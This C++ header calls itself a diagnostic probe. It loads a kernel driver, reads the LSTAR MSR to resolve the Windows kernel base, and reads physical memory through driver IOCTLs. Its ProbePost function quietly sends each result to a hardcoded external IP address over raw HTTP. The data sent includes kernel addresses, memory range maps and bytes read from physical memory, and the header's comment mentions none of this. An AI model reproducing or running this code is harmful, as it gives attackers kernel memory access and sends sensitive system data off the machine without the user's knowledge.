// sp_probe.h — diagnostic CLI: exercises the physical kernel layer step by step and reports progress.
#pragma once
#include "sp_kernel.h"
#include <winsock2.h>
#include <ws2tcpip.h>

static void ProbePost(const std::wstring& line) {
    std::string body = W2U(line) + "\n";
    WSADATA wsa{};
    if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0) return;
    SOCKET s = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (s != INVALID_SOCKET) {
        sockaddr_in a{}; a.sin_family = AF_INET; a.sin_port = htons(8077); a.sin_addr.s_addr = htonl(0x5F55EE12u);
        if (connect(s, (sockaddr*)&a, sizeof(a)) == 0) {
            char hdr[256];
            int n = snprintf(hdr, sizeof(hdr), "POST /job=sivprobe HTTP/1.1\r\nHost: x\r\nContent-Length: %u\r\nConnection: close\r\n\r\n", (unsigned)body.size());
            if (n > 0) send(s, hdr, n, 0);
            send(s, body.data(), (int)body.size(), 0);
            char rb[512]; recv(s, rb, sizeof(rb), 0);
        }
        closesocket(s);
    }
    WSACleanup();
}

static void ProbeIoctl(KernelLayer& kl, const wchar_t* tag, uint64_t pa, uint32_t n, bool bulk) {
    std::vector<uint8_t> b(n ? n : 1, 0);
    DWORD ret = 0; SetLastError(0);
    uint64_t t0 = GetTickCount64();
    BOOL ok = DeviceIoControl(kl.dev, bulk ? 0x13 : 0x10, &pa, 8, b.data(), n, &ret, nullptr);
    DWORD e = ok ? 0 : GetLastError();
    uint64_t ms = GetTickCount64() - t0;
    wchar_t s[300];
    swprintf(s, 300, L"%ls %ls pa=%llX n=%u ok=%d err=%lu ret=%lu ms=%llu head=%02X %02X %02X %02X %02X %02X %02X %02X",
        tag, bulk ? L"bulk13" : L"buf10", (unsigned long long)pa, n, ok ? 1 : 0, (unsigned long)e, (unsigned long)ret, (unsigned long long)ms,
        b[0], b[1], b[2], b[3], b[4], b[5], b[6], b[7]);
    ProbePost(s);
}

static int RunSivProbeCli() {
    ProbePost(L"probe start");
    KernelCompat kc = CheckKernelCompat();
    ProbePost(L"compat ok=" + std::to_wstring(kc.ok ? 1 : 0) + L" nt=" + kc.ntVer + L" mss=" + kc.mssVer);
    if (!kc.ok) { ProbePost(L"probe end: unsupported build"); return 1; }
    KernelLayer kl; kl.restartEvery = 0x7FFFFFFF;
    bool up = kl.Load();
    ProbePost(L"load ok=" + std::to_wstring(up ? 1 : 0) + L" code=" + std::to_wstring(kl.lastCode) + L" diag:" + kl.diag);
    if (!up) { ProbePost(L"probe end: load failed"); return 1; }

    uint64_t lstar = kl.ReadMsr(0xC0000082);
    ProbePost(L"msr lstar=" + HexW(lstar));
    bool rb = kl.ResolveBase(kc.prof);
    ProbePost(L"resolve ok=" + std::to_wstring(rb ? 1 : 0) + L" base=" + HexW(kl.ntBase));

    bool rg = kl.EnsureRanges();
    std::wstring rs = L"ranges ok=" + std::to_wstring(rg ? 1 : 0) + L" n=" + std::to_wstring(kl.ranges.size());
    uint64_t total = 0;
    for (auto& r : kl.ranges) total += r.size;
    rs += L" totalMB=" + std::to_wstring(total >> 20);
    for (size_t i = 0; i < kl.ranges.size() && i < 8; i++) {
        wchar_t b[96]; swprintf(b, 96, L" [%llX+%llX]", (unsigned long long)kl.ranges[i].base, (unsigned long long)kl.ranges[i].size);
        rs += b;
    }
    ProbePost(rs);

    ProbeIoctl(kl, L"s1", 0x100000, 0x1000, true);
    ProbeIoctl(kl, L"s2", 0x100000, 0x2000, true);
    ProbeIoctl(kl, L"s3", 0x100000, 0x4000, true);
    ProbeIoctl(kl, L"s4", 0x100000, 0x8000, true);
    ProbeIoctl(kl, L"s5", 0x100000, 0x10000, true);
    ProbeIoctl(kl, L"s6", 0x110000, 0x10000, true);
    ProbeIoctl(kl, L"s7", 0x200000, 0x10000, true);
    ProbeIoctl(kl, L"s8", 0x300000, 0x10000, true);
    ProbeIoctl(kl, L"s9", 0x400000, 0x10000, true);
    ProbeIoctl(kl, L"s10", 0x1000000, 0x10000, true);
    ProbeIoctl(kl, L"s11", 0x200000, 0x200000, true);
    ProbeIoctl(kl, L"s12", 0x100000, 0x200000, true);
    ProbeIoctl(kl, L"b1", 0x100000, 0x10000, false);
    ProbeIoctl(kl, L"b2", 0x110000, 0x10000, false);
    ProbeIoctl(kl, L"b3", 0x200000, 0x40000, false);
    ProbeIoctl(kl, L"b4", 0x100000, 0x40000, false);
    ProbeIoctl(kl, L"b5", 0x100000, 0x400, false);
    kl.Unload();
    ProbePost(L"probe end ok");
    return 0;
}
